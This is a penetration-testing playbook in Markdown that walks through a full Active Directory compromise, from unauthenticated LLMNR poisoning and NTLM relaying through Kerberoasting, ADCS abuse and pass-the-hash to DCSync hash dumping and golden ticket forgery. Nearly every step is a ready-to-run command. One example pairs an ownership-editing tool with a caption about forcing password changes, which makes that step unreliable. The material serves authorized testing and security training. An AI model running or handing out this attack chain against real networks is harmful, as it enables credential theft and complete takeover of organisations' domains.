# 🏢 Playbook: Active Directory Attack Path

> A cohesive "Zero to Domain Admin" playbook. Active Directory is an interconnected web; this is the chronological attack path you should attempt on an engagement.

---

## Phase 1: Unauthenticated Attacks (No Credentials Yet)

### 1. LLMNR / NBT-NS Poisoning
Listen for broadcast requests and poison them to capture NTLMv2 hashes.
```bash
sudo responder -I tun0 -rdw
# If you catch a hash, crack it:
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

### 2. IPv6 DNS Takeover (mitm6)
If IPv6 is enabled on the network, you can take over DNS and relay authentication.
```bash
sudo mitm6 -d <DOMAIN>
# Leave it running, then setup your relay server in another terminal:
impacket-ntlmrelayx -6 -t ldaps://<DC_IP> -wh attacker-wpad -l lootme
```

### 3. SMB Relaying 
If SMB signing is disabled on workstations/servers, relay captured hashes instead of cracking them!
```bash
# 1. Identify hosts with SMB signing disabled:
netexec smb <SUBNET> --gen-relay-list targets.txt

# 2. Turn off SMB/HTTP in Responder.conf to avoid conflicts.

# 3. Start relay tool:
impacket-ntlmrelayx -tf targets.txt -smb2support

# 4. Start Responder to catch and push traffic to relay tool.
```

### 4. AS-REP Roasting
Find users that don't require Kerberos pre-authentication and steal their hashes.
```bash
kerbrute userenum -d <DOMAIN> --dc <DC_IP> users.txt
impacket-GetNPUsers <DOMAIN>/ -usersfile valid_users.txt -no-pass -dc-ip <DC_IP>
# Crack hash: hashcat -m 18200 hash.txt rockyou.txt
```

---

## Phase 2: Authenticated Enumeration (Got Your First Valid Account!)

As soon as you have **any** valid domain credentials (even a low-privilege user):

### 1. BloodHound (The AD Map)
Collect all the data to find the shortest path to Domain Admin.
```bash
bloodhound-python -c All -u '<USER>' -p '<PASS>' -d <DOMAIN> -ns <DC_IP>
```
*Import the `.json` files into BloodHound and look for "Shortest Path to Domain Admin".*

### 2. General Enumeration (netexec)
Check exactly what your user has access to across the whole network.
```bash
# Where am I a local admin? (Pwn3d!)
netexec smb <SUBNET> -u '<USER>' -p '<PASS>'

# Enumerate all domain users and groups
netexec smb <DC_IP> -u '<USER>' -p '<PASS>' --users --groups

# Enumerate all shares in the domain (hunting for passwords/configs)
netexec smb <DC_IP> -u '<USER>' -p '<PASS>' --shares
```

### 3. Kerberoasting
Request Service Tickets (TGS) for service accounts and crack them offline. Service accounts often have high privileges.
```bash
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC_IP> -request
# Crack hash: hashcat -m 13100 hash.txt rockyou.txt
```

---

## Phase 3: Privilege Escalation & Lateral Movement

### 1. Group Policy / ACL Abuse
Follow your BloodHound path. Do you have `GenericWrite`, `ForceChangePassword`, or `WriteDacl` over another user or group?
```bash
# E.g., force change password of an admin account if you have rights
impacket-owneredit <DOMAIN>/<USER>:<PASS> -action write -target <VICTIM>
```

### 2. Active Directory Certificate Services (ADCS)
Are there vulnerable certificate templates?
```bash
netexec ldap <DC_IP> -u '<USER>' -p '<PASS>' -M adcs
# Check certipy for ESC1, ESC8, etc.
certipy find -u '<USER>'@<DOMAIN> -p '<PASS>' -dc-ip <DC_IP>
```

### 3. Pass-the-Hash
Jump between machines using NTLM hashes instead of passwords.
```bash
evil-winrm -i <TARGET> -u <USER> -H <NTLM_HASH>
impacket-psexec <DOMAIN>/<USER>@<TARGET> -hashes :<NTLM_HASH>
```

### 4. Overpass-the-Hash / Pass-the-Ticket
If you extract a Kerberos ticket (`.kirbi` or `ccache`), pass it to access services.
```bash
export KRB5CCNAME=path/to/ticket.ccache
impacket-psexec <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

---

## Phase 4: Domain Domination

### 1. DCSync (Extracting all Domain Hashes)
If you gain Domain Admin, `Replicating Directory Changes` rights, or compromise the DC.
```bash
# Dump every hash in the domain, including the all-powerful krbtgt
impacket-secretsdump <DOMAIN>/<ADMIN_USER>:<PASS>@<DC_IP>
```

### 2. Golden Ticket Submission
Once you have the `krbtgt` NTLM hash (from DCSync), you can forge a Kerberos ticket that grants Domain Admin access *for up to 10 years*.
```bash
impacket-ticketer -nthash <KRBTGT_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec <DOMAIN>/Administrator@<DC_IP> -k -no-pass
```

> 📖 **Deep Dive:** [[Active Directory Pentesting|Pentest-Notes-Active-Directory-Pentesting]] · [[Kerberoast|Resources-Cheat-Sheets-Kerberoast]] · [[BloodHound|Pentest-Notes-Active-Directory-Pentesting-Bloodhound]] · [[Impacket Tools|Pentest-Notes-Active-Directory-Pentesting-Tools-Impacket]]
